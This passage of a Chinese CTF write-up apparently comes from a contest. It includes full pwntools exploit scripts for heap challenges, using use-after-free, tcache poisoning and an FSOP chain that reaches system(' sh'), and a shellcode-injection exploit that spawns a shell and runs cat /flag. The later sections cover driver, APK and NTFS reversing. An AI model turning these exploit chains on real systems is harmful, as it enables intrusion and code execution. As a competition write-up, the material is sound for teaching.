def inspect(io, idx):
    menu(io, 3)
    io.recvuntil(b"Index: ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"Data: ")
    data = io.recvn(SIZE)
    io.recvn(1)
    return data


def discard(io, idx):
    menu(io, 4)
    io.recvuntil(b"Index: ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"Voucher discarded")


def unlock(io):
    menu(io, 5)
    return io.recvrepeat(1)


def main():
    io = start()

    store(io, 0)
    discard(io, 0)

    leak = u64(inspect(io, 0)[:8])
    log.info("safe-linking key = %#x", leak)

    rewrite(io, 0, b"A" * 8 + p64(0))
    discard(io, 0)

    store(io, 1)
    rewrite(io, 1, p64(leak ^ TARGET) + p64(0))

    store(io, 2)
    store(io, 3)

    rewrite(io, 3, p64(MAGIC))
    print(unlock(io).decode(errors="ignore"))


if __name__ == "__main__":
    main()
```

本地运行：

```bash
python3 solve.py
```

远程运行：

```bash
python3 solve.py REMOTE
```

---

### 运行结果

远程实测输出：

```text
[*] safe-linking key = 0x555556f55
flag{1jsllnm4v11b7612pk9v1hq1uaprsncr}
```

## DynamicExitBistro

### 题目描述

题目给了一个带模型校验逻辑的 64 位 ELF：

```text
exit_bistro
libc.so.6
ld-linux-x86-64.so.2
model_public/
├── inputs.npy
└── public.json
```

远程服务信息：

```text
36.213.142.14:22426
```

程序启动后是一个餐厅菜单：

```text
0. submit model head
1. reserve table
2. revise active order
3. review ticket
4. close ticket
5. restamp closed ticket
6. leave
7. rush reservation
```

通过模型认证后会多出隐藏功能：

```text
8. service ritual
```

保护情况如下：

```text
Full RELRO
Canary found
NX enabled
PIE enabled
FORTIFY enabled
SHSTK enabled
IBT enabled
```

---

### 题目逻辑

`model_public/public.json` 中给出了公开参数：

```json
{
  "q": 65537,
  "noise_bound": 2,
  "num_samples": 32,
  "secret_bound": 40
}
```

程序启动时会在进程内随机生成 8 个 secret，范围大致为：

```text
[-40, 40]
```

随后使用程序内置的 32 x 8 矩阵生成模型输出：

```text
output[i] = mix[i] * secret + noise[i] mod 65537
noise[i] ∈ [-2, 2]
```

`submit model head` 要提交的不是 32 个输出，而是这 8 个 secret。

也就是说题目表面是 CNN gate，实际是一个小维度 LWE 恢复问题。

---

### 漏洞点

票据结构大致如下：

```c
struct ticket {
    char *ptr;
    size_t size;
    int state;
    int stamp;
};
```

关键菜单行为：

```text
7. rush reservation      malloc(size)，创建 active ticket
2. revise active order   read 到 active ticket 的 ptr
3. review ticket         write(ptr, size)
4. close ticket          free(ptr)，但不清空指针
5. restamp closed ticket 对 closed ticket 执行 *(ptr + 8) = stamp
```

漏洞是标准 UAF：

1. `close` 释放 chunk 后没有清空 `ptr`；
2. `review` 仍然可以读取 freed chunk；
3. `restamp` 可以写 freed chunk 的 `key` 字段；
4. 多次 `restamp + close` 可以绕过新版 glibc 的 tcache double free 检测；
5. 通过 tcache poisoning 可以让后续 `malloc` 返回任意可控地址附近。

---

### 泄露模型输出

程序最开始会分配一个 `0x110` 大小的堆块保存模型输出，堆上内容前缀为：

```text
LOUTPUTS
```

真实 32 个输出位于：

```text
heap_page + 0x2b0
```

利用流程：

1. `rush(0, 0x100)` 申请一个 `0x110` chunk；
2. `close(0)` 后 `review(0)` 读取 freed chunk 的 safe-linking 值；
3. 由泄露值恢复 `heap_page`；
4. 目标地址设为 `heap_page + 0x2b0`；
5. 对同一个 chunk 执行三次 free，配合 `restamp` 清 key；
6. tcache poisoning 到模型输出地址；
7. 再次 `review` 伪造 ticket，即可读出 32 个模型输出。

由于目标地址被作为 tcache chunk 取出时会改写第二个 qword，因此 `outputs[1]` 会被破坏为 0，恢复 secret 时忽略第 1 条方程即可。

---

### 恢复 signed heads

拿到 32 个输出后，选 8 条可逆方程，枚举噪声：

```text
noise ∈ [-2, 2]^8
```

每次反解候选 secret，再用剩余 31 条方程验证：

```python
if all(abs(center(outputs[i] - pred[i])) <= 2 for i in known):
    return cand
```

因为维度只有 8，噪声范围也只有 5 种，枚举量可以接受。

恢复出 secret 后提交：

```text
0. submit model head
```

远程实测可以得到：

```text
model accepted
```

---

### 隐藏 ritual

认证成功后出现隐藏菜单：

```text
8. service ritual
```

该功能会读取 6 个 seasoning numbers，并用类似 hash 的方式更新状态：

```c
state ^= (state << 6) + (state >> 2) + 0x9e3779b97f4a7c15 + input
```

最后判断：

```text
(state ^ gate) & 0xfff == 0x641
```

可以固定前 5 个输入为 0，反推最后一个输入的低 12 位，使其稳定输出：

```text
the chef nods
```

### Exp
```
from itertools import combinations, product
from pathlib import Path

from pwn import *


context.binary = exe = ELF("./exit_bistro", checksec=False)
libc = ELF("./libc.so.6", checksec=False)
context.log_level = args.LOG or "info"

Q = 65537
MODEL_OUT_OFF = 0x2B0
RITUAL_CONST = 0x9E3779B97F4A7C15


def start():
    if args.REMOTE:
        return remote(args.HOST, int(args.PORT))
    return process(["./ld-linux-x86-64.so.2", "--library-path", ".", "./exit_bistro"])


def load_mix():
    data = exe.read(0x3320, 0x800)
    return [list(unpack_many(data[i * 64 : (i + 1) * 64], 64, endian="little")) for i in range(32)]


def center(x):
    x %= Q
    return x - Q if x > Q // 2 else x


def mat_inv_mod(mat):
    n = len(mat)
    a = [[x % Q for x in row] + [1 if i == j else 0 for j in range(n)] for i, row in enumerate(mat)]
    for col in range(n):
        pivot = next((r for r in range(col, n) if a[r][col] % Q), None)
        if pivot is None:
            return None
        a[col], a[pivot] = a[pivot], a[col]
        inv = pow(a[col][col], -1, Q)
        a[col] = [(v * inv) % Q for v in a[col]]
        for r in range(n):
            if r == col:
                continue
            factor = a[r][col] % Q
            if factor:
                a[r] = [(a[r][c] - factor * a[col][c]) % Q for c in range(2 * n)]
    return [row[n:] for row in a]


def mat_vec_mul(mat, vec):
    return [sum(row[i] * vec[i] for i in range(len(vec))) % Q for row in mat]


def recover_secret(outputs, bad_indices=()):
    mix = load_mix()
    known = [i for i in range(len(mix)) if i not in set(bad_indices)]
    for rows in combinations(known, 8):
        sub = [mix[i] for i in rows]
        inv = mat_inv_mod(sub)
        if inv is None:
            continue
        y = [outputs[i] for i in rows]
        for noise in product(range(-2, 3), repeat=8):
            rhs = [(y[i] - noise[i]) % Q for i in range(8)]
            cand = [center(v) for v in mat_vec_mul(inv, rhs)]
            if any(v < -40 or v > 40 for v in cand):
                continue
            pred = mat_vec_mul(mix, [v % Q for v in cand])
            if all(abs(center(outputs[i] - pred[i])) <= 2 for i in known):
                return cand
    raise RuntimeError("secret not found")


def menu(io, choice):
    io.recvuntil(b"choice: ")
    io.sendline(str(choice).encode())


def rush(io, idx, size):
    menu(io, 7)
    io.recvuntil(b"ticket: ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"size: ")
    io.sendline(str(size).encode())


def revise(io, idx, data):
    menu(io, 2)
    io.recvuntil(b"ticket: ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"notes: ")
    io.send(data)


def review(io, idx, size):
    menu(io, 3)
    io.recvuntil(b"ticket: ")
    io.sendline(str(idx).encode())
    io.recvuntil(f"ticket[{idx}]: ".encode())
    data = io.recvn(size)
    io.recvn(1)
    return data


def close_ticket(io, idx):
    menu(io, 4)
    io.recvuntil(b"ticket: ")
    io.sendline(str(idx).encode())


def restamp(io, idx, stamp):
    menu(io, 5)
    io.recvuntil(b"ticket: ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"stamp: ")
    io.sendline(str(stamp).encode())


def submit_head(io, secret):
    menu(io, 0)
    for i, v in enumerate(secret):
        io.recvuntil(f"head[{i}]: ".encode())
        io.sendline(str(v).encode())


def ritual(io, nums, at_prompt=False):
    if at_prompt:
        io.sendline(b"8")
    else:
        menu(io, 8)
    io.recvuntil(b"six seasoning numbers:")
    for v in nums:
        io.sendline(str(v).encode())


def make_ritual_nums(secret):
    gate = (secret[3] ^ secret[0] ^ secret[7]) & 0xFFFFFFFF
    state = gate ^ RITUAL_CONST
    nums = [0, 0, 0, 0, 0]
    for v in nums:
        state ^= (((state << 6) + (state >> 2) + RITUAL_CONST + v) & ((1 << 64) - 1))
    want = (gate ^ 0x641) & 0xFFF
    base = ((state << 6) + (state >> 2) + RITUAL_CONST) & 0xFFF
    last = (((state & 0xFFF) ^ want) - base) & 0xFFF
    nums.append(last)
    return nums


def dump_tickets(io, indices):
    if args.REMOTE:
        return
    maps = Path(f"/proc/{io.pid}/maps").read_text()
    pie_line = next(line for line in maps.splitlines() if "/exit_bistro" in line and "rw-p" in line)
    pie_rw = int(pie_line.split()[0].split("-")[0], 16)
    pie_base = pie_rw - 0x6000
    table = pie_base + 0x60E0
    with open(f"/proc/{io.pid}/mem", "rb", buffering=0) as mem:
        mem.seek(table)
        tab = mem.read(24 * 32)
    for i in indices:
        ptr, sz, state = unpack_many(tab[i * 24 : i * 24 + 24], 64, endian="little")
        log.info(f"ticket{i}: ptr={ptr:#x} size={sz:#x} stateq={state:#x}")


def main():
    io = start()

    real_model_outputs = None
    if args.DEBUGMEM and not args.REMOTE:
        io.recvuntil(b"choice: ")
        io.unrecv(b"choice: ")
        maps = Path(f"/proc/{io.pid}/maps").read_text()
        heap_line = next(line for line in maps.splitlines() if "[heap]" in line)
        heap_lo, heap_hi = [int(x, 16) for x in heap_line.split()[0].split("-")]
        with open(f"/proc/{io.pid}/mem", "rb", buffering=0) as mem:
            mem.seek(heap_lo)
            heap = mem.read(heap_hi - heap_lo)
        off = heap.find(b"LOUTPUTS")
        real_model_outputs = heap_lo + off + 8
        log.info(f"real_model_outputs = {real_model_outputs:#x}, off = {off:#x}")
        log.info("real first outputs = " + repr(list(unpack_many(heap[off + 8 : off + 8 + 0x40], 64, endian="little"))))

    chunk_req = 0x100
    rush(io, 0, chunk_req)
    close_ticket(io, 0)

    leak = u64(review(io, 0, 8))
    heap_page = leak << 12
    model_outputs = heap_page + MODEL_OUT_OFF
    if real_model_outputs:
        log.info(f"delta(real - guessed) = {real_model_outputs - model_outputs:#x}")
    log.success(f"heap_page = {heap_page:#x}, model_outputs = {model_outputs:#x}")

    restamp(io, 0, 0)
    close_ticket(io, 0)
    restamp(io, 0, 0)
    close_ticket(io, 0)

    rush(io, 1, chunk_req)
    encoded_target = model_outputs ^ leak
    revise(io, 1, p64(encoded_target).ljust(chunk_req, b"A"))
    if args.DEBUGMEM and not args.REMOTE:
        a_ptr = heap_page + 0x3C0
        with open(f"/proc/{io.pid}/mem", "rb", buffering=0) as mem:
            mem.seek(a_ptr)
            log.info("A after revise = " + hexdump(mem.read(0x20)))
    rush(io, 2, chunk_req)
    rush(io, 3, chunk_req)

    if args.DEBUGMEM and not args.REMOTE:
        dump_tickets(io, range(4))
        with open(f"/proc/{io.pid}/mem", "rb", buffering=0) as mem:
            mem.seek(model_outputs)
            mo = mem.read(0x80)
        log.info("model now = " + repr(list(unpack_many(mo[:0x40], 64, endian="little"))))

    raw = review(io, 3, 0x100)
    outputs = list(unpack_many(raw, 64, endian="little"))
    log.info("outputs = " + repr(outputs))

    secret = recover_secret(outputs, bad_indices={1})
    log.success("secret = " + repr(secret))

    submit_head(io, secret)
    res = io.recvuntil(b"choice: ", timeout=2)
    log.info(res.decode("latin1", errors="ignore"))

    if args.NOD:
        nums = make_ritual_nums(secret)
        log.success("ritual nums = " + repr(nums))
        ritual(io, nums, at_prompt=True)
        if args.LEAVE:
            menu(io, 6)
    elif args.RITUAL:
        nums = [int(x) for x in (args.NUMS or "0,0,0,0,0,0").split(",")]
        ritual(io, nums, at_prompt=True)
        if args.LEAVE:
            menu(io, 6)

    if args.SHELL:
        # Leak libc from unsorted bin.
        rush(io, 10, 0x4F0)
        rush(io, 11, 0x20)
        close_ticket(io, 10)
        leak_libc = u64(review(io, 10, 8))
        if args.DEBUGMEM and not args.REMOTE:
            maps = Path(f"/proc/{io.pid}/maps").read_text()
            libc_line = next(line for line in maps.splitlines() if "/libc.so.6" in line and "r--p" in line)
            real_libc = int(libc_line.split()[0].split("-")[0], 16)
            log.info(f"real libc = {real_libc:#x}, leak offset = {leak_libc - real_libc:#x}")
        libc.address = leak_libc - int(args.UNSORTED_OFF or "0x1d3d00", 0)
        log.success(f"libc = {libc.address:#x}, unsorted = {leak_libc:#x}")

        mask = heap_page >> 12
        fake_file_addr = heap_page + 0x4D0
        wide_data_addr = heap_page + 0x5E0
        wide_vtable_addr = heap_page + 0x6F0
        poison_chunk_addr = heap_page + 0x800

        fake_file = bytearray(b"\x00" * chunk_req)
        fake_file[:4] = b" sh\x00"
        fake_file[0x20:0x28] = p64(0)
        fake_file[0x28:0x30] = p64(1)
        fake_file[0x88:0x90] = p64(fake_file_addr + 0x90)
        fake_file[0xA0:0xA8] = p64(wide_data_addr)
        fake_file[0xD8:0xE0] = p64(libc.sym._IO_wfile_jumps)

        fake_wide_data = bytearray(b"\x00" * chunk_req)
        fake_wide_data[0x18:0x20] = p64(0)
        fake_wide_data[0x30:0x38] = p64(0)
        fake_wide_data[0xE0:0xE8] = p64(wide_vtable_addr)

        fake_wide_vtable = bytearray(b"\x00" * chunk_req)
        fake_wide_vtable[0x68:0x70] = p64(libc.sym.system)

        rush(io, 12, chunk_req)
        rush(io, 13, chunk_req)
        rush(io, 14, chunk_req)
        revise(io, 12, bytes(fake_file))
        revise(io, 13, bytes(fake_wide_data))
        revise(io, 14, bytes(fake_wide_vtable))

        rush(io, 15, chunk_req)
        close_ticket(io, 15)
        restamp(io, 15, 0)
        close_ticket(io, 15)
        restamp(io, 15, 0)
        close_ticket(io, 15)

        target = libc.sym._IO_list_all - 0x10
        encoded = target ^ mask
        log.info(
            f"tcache mask = {mask:#x}, fake_file = {fake_file_addr:#x}, "
            f"_IO_list_all chunk = {target:#x}, encoded = {encoded:#x}"
        )
        rush(io, 16, chunk_req)
        revise(io, 16, p64(encoded).ljust(chunk_req, b"B"))
        rush(io, 17, chunk_req)
        rush(io, 18, chunk_req)
        revise(io, 18, (b"A" * 0x10 + p64(fake_file_addr)).ljust(chunk_req, b"\x00"))

        menu(io, 6)
        if args.CATFLAG:
            io.sendline((args.POSTCMD or "cat /flag* /home/*/flag*; exit").encode())
            data = io.recvrepeat(2)
            if data:
                print(data.decode("latin1", errors="ignore"))
            return

    io.interactive()


if __name__ == "__main__":
    main()

```
## StackPwn

### 题目描述

题目给了一个 64 位 ELF 服务，描述中提到程序提供简单交互，同时留下了可以影响程序行为的空间。

远程服务信息：

```text
36.213.142.102:28370
```

最终远程打出的 flag 为：

```text
flag{1jslb7ddb6kg1a1udk4j7jq5dbs5ihrg}
```

---

### 初步分析

附件解压后只有一个二进制文件：

```bash
unzip -l StackPwn_da8022ff5d764acce9b3e56b6931b059.zip
```

内容如下：

```text
attachment
```

查看文件类型和保护：

```bash
file attachment
checksec --file=attachment
```

结果为：

```text
attachment: ELF 64-bit LSB executable, x86-64, dynamically linked, not stripped
RELRO           Partial RELRO
STACK CANARY    No canary found
NX              NX enabled
PIE             No PIE
```

虽然开启了 NX，但程序本身会申请一块可读、可写、可执行的内存，因此本题不需要 ret2libc 或 ROP，直接写入 shellcode 即可。

---

### 漏洞分析

先看 `main`：

```asm
00000000004013f5 <main>:
  401402: call   401216 <init>
  40140c: call   4012b4 <banner>
  401416: call   401335 <shellcode>
```

`init` 中有一段关键逻辑：

```asm
40127a: mov    $0x1000,%esi
40127f: mov    $0x0,%edi
401284: call   4010d0 <mmap@plt>
401289: mov    %rax,0x2e30(%rip)        # 4040c0 <buf>
40129a: lea    0xd67(%rip),%rax         # "gift: %p"
4012a9: call   4010f0 <printf@plt>
```

这里调用的是：

```c
mmap(NULL, 0x1000, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0)
```

也就是说，程序主动申请了一块 `RWX` 内存，并把地址保存到全局变量 `buf` 中。

同时程序还会打印：

```text
gift: %p
```

不过这个地址泄露在本题中并不是必须的，因为后面程序会直接跳到 `buf` 执行。

---

### 执行 shellcode

继续看 `shellcode` 函数：

```asm
401360: mov    0x2d59(%rip),%rax        # 4040c0 <buf>
401367: mov    $0x100,%edx
40136c: mov    %rax,%rsi
40136f: mov    $0x0,%edi
401374: call   401120 <read@plt>

...

4013b5: mov    0x2d04(%rip),%rax        # 4040c0 <buf>
4013bc: mov    %rax,%rdx
4013c4: call   *%rdx
```

逻辑等价于：

```c
read(0, buf, 0x100);
((void (*)())buf)();
```

因此利用方式非常直接：

1. 第一轮输入名字，随便输入即可；
    
2. 第二轮输入 amd64 `/bin/sh` shellcode；
    
3. 程序执行 `call buf` 后进入 shell；
    
4. 发送 `cat /flag` 等命令读取 flag。
    

需要注意的是，第二次 `read` 最多读取 `0x100` 字节，如果 shellcode 后面立刻跟第一条 shell 命令，可能会被这次 `read` 一起吞掉。因此 exp 中在发送 shellcode 后加了短暂 `sleep(0.3)`，再发送 `cat flag` 命令。

---

### EXP

```python
import os
from pathlib import Path
from zipfile import ZipFile

from pwn import *


BASE_DIR = Path(__file__).resolve().parent
BIN_PATH = BASE_DIR / "extracted" / "attachment"


def ensure_binary():
    if BIN_PATH.exists():
        return

    zips = sorted(BASE_DIR.glob("StackPwn_*.zip"))
    if not zips:
        raise FileNotFoundError("missing extracted/attachment and StackPwn_*.zip")

    BIN_PATH.parent.mkdir(exist_ok=True)
    with ZipFile(zips[0]) as zf:
        zf.extractall(BIN_PATH.parent)
    BIN_PATH.chmod(0o755)


ensure_binary()
context.binary = ELF(str(BIN_PATH), checksec=False)
context.arch = "amd64"
context.log_level = "info"

HOST = args.HOST or "127.0.0.1"
PORT = int(args.PORT or 9999)


def start():
    if args.REMOTE:
        return remote(HOST, PORT)
    return process([os.fsencode(BIN_PATH)])


def build_shellcode():
    return asm(shellcraft.sh())


def show_clean(data):
    text = data.replace(b"\x00", b"").decode(errors="ignore")
    for line in text.splitlines():
        if line.strip():
            print(line)


def main():
    io = start()

    io.sendlineafter(b"> ", b"A")

    sc = build_shellcode()
    log.info(f"shellcode length: {len(sc)} bytes")
    io.sendafter(b"Input your shellcode!\n", sc)

    # read() may otherwise eat the first shell command together with shellcode
    sleep(0.3)
    io.sendline(b"cat /flag /flag.txt /home/ctf/flag /home/ctf/flag.txt ./flag ./flag.txt 2>/dev/null")

    if args.SHELL:
        io.interactive()
        return

    data = io.recvrepeat(1)
    if data:
        show_clean(data)


if __name__ == "__main__":
    main()
```

---

### 使用方法

本地运行：

```bash
cd ~/Desktop/share/比赛/26香港ai赛/pwn/StackPwn
python3 exp.py
```

远程运行：

```bash
cd ~/Desktop/share/比赛/26香港ai赛/pwn/StackPwn
python3 exp.py REMOTE HOST=36.213.142.102 PORT=28370
```

如果需要交互 shell：

```bash
python3 exp.py REMOTE HOST=36.213.142.102 PORT=28370 SHELL=1
```

---

### 运行结果

本地运行结果：

```text
[*] shellcode length: 48 bytes
> The player start to play the shellcode game.
His name is: A
flag{shanlinyun_sb}
```

远程运行结果：

```text
[*] shellcode length: 48 bytes
> The player start to play the shellcode game.
His name is: A
flag{1jslb7ddb6kg1a1udk4j7jq5dbs5ihrg}
flag{1jslb7ddb6kg1a1udk4j7jq5dbs5ihrg}
```

最终 flag：

```text
flag{1jslb7ddb6kg1a1udk4j7jq5dbs5ihrg}
```

# Reverse
## Driver

### 题目描述

题目给了两个文件：

```text
link.exe
Driver.sys
```

现象是用户态程序无法正常连接驱动，并且重新连接驱动时需要重新输入密钥。题目还给了一个提示：

```text
缺失的符号 md5 = f2c6151d6c0d99f3666129b97e2100f5
```

目标是修复程序连接驱动，并还原最终 flag。

---

### 初步分析

解压后先查看文件类型：

```bash
file link.exe Driver.sys
```

结果发现：

```text
link.exe:   PE32+ executable, x86-64
Driver.sys: data
```

`link.exe` 是正常的 PE 文件，但 `Driver.sys` 被识别成了普通 data，说明驱动文件头或整体结构被破坏。

查看 `Driver.sys` 文件头：

```bash
xxd Driver.sys | head
```

正常 PE 文件应以：

```text
4D 5A
```

也就是 `MZ` 开头。

但当前文件开头类似：

```text
09 5A 90 00 47 00 00 00 ...
```

可以看到第 0 字节不是 `4D`，而是 `09`。

尝试异或：

```text
09 ^ 44 = 4D
```

继续观察后发现，每隔 4 字节的位置都存在类似规律：

```text
offset % 4 == 0 的字节都被 XOR 0x44
```

---

### 修复 Driver.sys

写脚本修复驱动：

```python
from pathlib import Path

data = bytearray(Path("Driver.sys").read_bytes())

for i in range(0, len(data), 4):
    data[i] ^= 0x44

Path("Driver_fixed.sys").write_bytes(data)
```

再次查看文件类型：

```bash
file Driver_fixed.sys
```

得到：

```text
Driver_fixed.sys: PE32+ executable for MS Windows 10.00 (native), x86-64
```

说明驱动已经成功恢复。

---

### 分析驱动符号链接

对修复后的驱动提取字符串：

```bash
strings -el Driver_fixed.sys
```

可以看到关键字符串：

```text
\??\DeviceDrive
\Device\MYDEVICE
```

这说明驱动创建的符号链接是：

```text
\??\DeviceDrive
```

对应用户态打开路径应该是：

```text
\\.\DeviceDrive
```

---

### 修复 link.exe 中的连接名

继续查看 `link.exe` 字符串：

```bash
strings link.exe
```

可以发现：

```text
input
\\.\Device?????
flag:
```

其中连接驱动的路径被写成了：

```text
\\.\Device?????
```

题目给了缺失符号的 MD5：

```text
f2c6151d6c0d99f3666129b97e2100f5
```

计算：

```python
import hashlib

print(hashlib.md5(b"Drive").hexdigest())
```

结果为：

```text
f2c6151d6c0d99f3666129b97e2100f5
```

所以缺失的 5 个字符是：

```text
Drive
```

也就是需要把：

```text
\\.\Device?????
```

修复为：

```text
\\.\DeviceDrive
```

可以直接二进制替换：

```python
from pathlib import Path

data = bytearray(Path("link.exe").read_bytes())

old = b"\\\\.\\Device?????"
new = b"\\\\.\\DeviceDrive"

assert old in data

data = data.replace(old, new)

Path("link_fixed.exe").write_bytes(data)
```

实际补丁只修改了 5 个字节：

```text
????? -> Drive
```

---

### 逆向 Driver.sys 校验逻辑

驱动中主要处理 `DeviceIoControl`。

在 `IRP_MJ_DEVICE_CONTROL` 中可以看到两个 IOCTL：

```text
0x222000
0x222400
```

关键校验逻辑在 `0x222000` 分支。

程序会将用户输入复制到 32 字节缓冲区，然后进行第一轮变换：

```c
for (int i = 1; i < 0x20; i++) {
    buf[i - 1] ^= ((buf[i - 1] % 0x12 + buf[i] + 5) ^ 0x34);
}
```

随后进入第二个校验函数。

校验函数大致逻辑如下：

```c
unsigned char tmp[0x20];
unsigned char k = 0x34;

for (int i = 0; i < len; i++) {
    tmp[i] = buf[i] ^ k;
    k = buf[i];
}

for (int i = 0; i < len; i++) {
    unsigned char old = tmp[i];
    tmp[i] = tmp[i] ^ k;
    k = old;

    if (tmp[i] != enc[i]) {
        return 0;
    }
}

return 1;
```

其中密文数组位于 `.data` 段：

```text
66 0a 09 e0 e2 e3 cb 09
14 15 0c 38 01 1f 05 42
71 6e 56 7a 00 20 e4 bf
e6 cd 28 30 2c 75 a0 3a
```

---

### 编写解密脚本

先还原第二层校验前的目标缓冲区，再逆向第一层变换。

完整脚本如下：

```python
enc = bytes.fromhex(
    "660a09e0e2e3cb0914150c38011f0542"
    "716e567a0020e4bfe6cd28302c75a03a"
)

# 逆第二层校验
candidates = []

for a0 in range(256):
    a = [a0]

    for i in range(1, 32):
        a.append(enc[i] ^ a[i - 1])

    p = [a[0] ^ 0x34]

    for i in range(1, 32):
        p.append(a[i] ^ p[i - 1])

    if p[-1] == (enc[0] ^ a0):
        candidates.append(bytes(p))

print("[+] second layer candidates:")
for c in candidates:
    print(c.hex())


# 逆第一层变换
def recover_input(target):
    solutions = [bytearray([target[-1]])]

    for idx in range(30, -1, -1):
        new_solutions = []

        for suffix in solutions:
            next_byte = suffix[0]

            for x in range(256):
                v = ((x % 0x12 + next_byte + 5) ^ 0x34) & 0xff
                out = x ^ v

                if out == target[idx]:
                    new_solutions.append(bytearray([x]) + suffix)

        solutions = new_solutions

    return solutions


for target in candidates:
    results = recover_input(target)

    for r in results:
        try:
            s = bytes(r).decode()
        except:
            continue

        if s.startswith("flag{"):
            print("[+] flag =", s)
```

运行结果：

```text
[+] flag = flag{wnNCZJbBOqL3QA1C1cypiKYII4}
```
## CodeSign

### 题目描述

题目给出一个移动端应用，界面提示访问已经被允许，但真正的秘密内容并没有直接显示。根据题意，需要分析应用内部如何判断是否展示内容，并还原隐藏结果。

### 解题思路

拿到题目文件后，发现是一个 Android 应用。题目名称为 `CodeSign`，结合描述中“访问已被允许，但秘密仍然没有出现在眼前”，可以推测本题重点可能和 APK 签名校验有关。

因此主要分析方向为：

1. 反编译 APK；
    
2. 查找主界面按钮或显示逻辑；
    
3. 分析应用是否读取自身签名；
    
4. 找到隐藏数据的解密方式；
    
5. 使用正确 key 还原 flag。
    

### 反编译分析

使用 jadx 打开 APK 后，定位到主 Activity：

```java
com.icqctf.signcheck.MainActivity
```

在 `MainActivity` 中可以看到主要逻辑大致如下：

```java
String sign = SignUtils.getAppSignature(context);
String result = decrypt(SECRET_DATA, sign);
```

程序并不是简单地在代码中直接写出 flag，而是先调用：

```java
SignUtils.getAppSignature(context)
```

获取当前 APK 的签名信息，然后将签名结果作为 key 去解密一段隐藏数据。

### 签名校验逻辑

继续查看 `SignUtils`，可以发现它会读取当前应用安装包的签名证书，并计算 SHA1：

```java
MessageDigest md = MessageDigest.getInstance("SHA1");
byte[] digest = md.digest(signature.toByteArray());
```

最终得到一个小写十六进制字符串。

也就是说，应用展示内容并不是只看“是否允许访问”，而是依赖 APK 当前签名。如果 APK 被重新打包、重新签名，签名值会变化，解密 key 也会变化，最终就无法解出正确内容。

通过分析原始 APK 的签名，得到 SHA1：

```text
0fbf65802a94649f01920c2a0966c2934e817f73
```

### 隐藏数据

在代码中可以找到一段被加密的字节数组：

```text
56 0a 03 01 4d 7c 7b 61 6d 25 40 5a 02 59 08 05 6f 73 40 42 04 10 41 3e 7b 08 58 51 1e
```

结合代码逻辑可知，该数据使用签名 SHA1 字符串作为 key 进行异或解密。

### 解密脚本

根据分析，写出解密脚本：

```python
enc = bytes.fromhex(
    "56 0a 03 01 4d 7c 7b 61 6d 25 40 5a 02 59 08 05 "
    "6f 73 40 42 04 10 41 3e 7b 08 58 51 1e"
)

key = b"0fbf65802a94649f01920c2a0966c2934e817f73"

flag = bytes([enc[i] ^ key[i % len(key)] for i in range(len(enc))])
print(flag.decode())
```

运行结果：

```text
flag{ICQ_Dyn4m1c_Byp4ss_K1ng}
```

### Flag

最终得到 flag：

```text
flag{ICQ_Dyn4m1c_Byp4ss_K1ng}
```
# Misc
## ntfs_dump

### 题目描述

某员工将数据隐藏到 `bin` 文件中，需要尽可能还原数据，并找出隐藏的 flag。
### 初步分析

附件解压后得到：

```text
ntfs_dump.bin
```

查看文件头：

```python
from pathlib import Path

data = Path("ntfs_dump.bin").read_bytes()
print(data[:16])
```

输出可以看到 NTFS 特征：

```text
b'\xebR\x90NTFS    ...'
```

说明该文件伪装成一个 NTFS dump。

继续解析 NTFS 启动扇区字段：

```python
bps = int.from_bytes(data[11:13], "little")
spc = data[13]
mft_lcn = int.from_bytes(data[48:56], "little")

print("bytes_per_sector =", bps)
print("sectors_per_cluster =", spc)
print("cluster_size =", bps * spc)
print("mft_lcn =", mft_lcn)
print("mft_offset =", mft_lcn * bps * spc)
```

可以得到：

```text
bytes_per_sector = 512
sectors_per_cluster = 8
cluster_size = 4096
mft_lcn = 4
mft_offset = 16384
```

但是继续分析发现，这个 dump 并不是一个正常可恢复的 NTFS 文件系统。主体区域充满了大量重复的文件头魔数，例如：

```text
PDF
GIF87a
GIF89a
ELF
MZ
RIFF
OggS
PK
PNG
JPG
```

这些魔数并不是正常文件，而是干扰用的模板数据。

---

### 发现重复噪声模板

从 `0x200` 附近开始，可以看到高度规律的重复字节流：

```text
PDF-GIF87aGIF89a\x7fELFMZRIFFOggSfLaC\x1aE\xdf\xa3PK\x03\x04\x89PNG\r\n\x1a\n\xff\xd8\xff\xe0%
```

该模板长度为 `55` 字节。

也就是说，题目故意在 bin 里填充大量常见文件头，用来误导 `binwalk`、`foremost`、`strings` 等工具。

噪声模板如下：

```python
noise = (
    b"PDF-GIF87aGIF89a"
    b"\x7fELF"
    b"MZ"
    b"RIFF"
    b"OggS"
    b"fLaC"
    b"\x1aE\xdf\xa3"
    b"PK\x03\x04"
    b"\x89PNG\r\n\x1a\n"
    b"\xff\xd8\xff\xe0%"
)

print(len(noise))
```

输出：

```text
55
```

因此，后续重点不能只依赖文件头扫描，而要找真正不属于模板的结构。

---

### 定位真实 ZIP 结构

虽然 dump 里有大量假的 `PK\x03\x04`，但真实 ZIP 的中央目录结构比较特殊：

```text
PK\x01\x02
PK\x05\x06
```

搜索真实 ZIP 中央目录：

```python
from pathlib import Path

data = Path("ntfs_dump.bin").read_bytes()

print(hex(data.find(b"PK\x01\x02")))
print(hex(data.find(b"PK\x05\x06")))
print(data.find(b"text.txt"))
```

得到：

```text
0x5b735
0x5b76b
374627
```

这里出现了真正的 ZIP 中央目录和文件名：

```text
text.txt
```

查看中央目录附近，可以看到：

```text
PK 01 02 ... text.txt
PK 05 06 ...
```

解析中央目录和 EOCD 后，可以得到关键信息：

```text
文件名：text.txt
文件大小：0x1090 = 4240 bytes
压缩大小：0x1090 = 4240 bytes
CRC32：0x2bcce130
中央目录偏移：0x10b6
中央目录大小：0x36
```

也就是说，真实 ZIP 的总大小应为：

```text
0x10b6 + 0x36 + 0x16 = 0x1102
```

换算成十进制：

```text
4354 bytes
```

---

### 重组 ZIP 文件

继续对 dump 中的异常片段进行匹配，发现真实 ZIP 被拆成了两段。

第一段在高地址附近，包含 ZIP 本地文件头和前半部分数据：

```text
0x591092 ~ 0x591911
```

这里前面的 `PK` 两个字节被伪装模板中的 `PK` 覆盖/借用，所以重组时需要手动补上：

```python
part1 = b"PK" + data[0x591092:0x591911]
```

第二段在低地址附近，包含后半部分数据、中央目录和 EOCD：

```text
0x5af00 ~ 0x5b781
```

```python
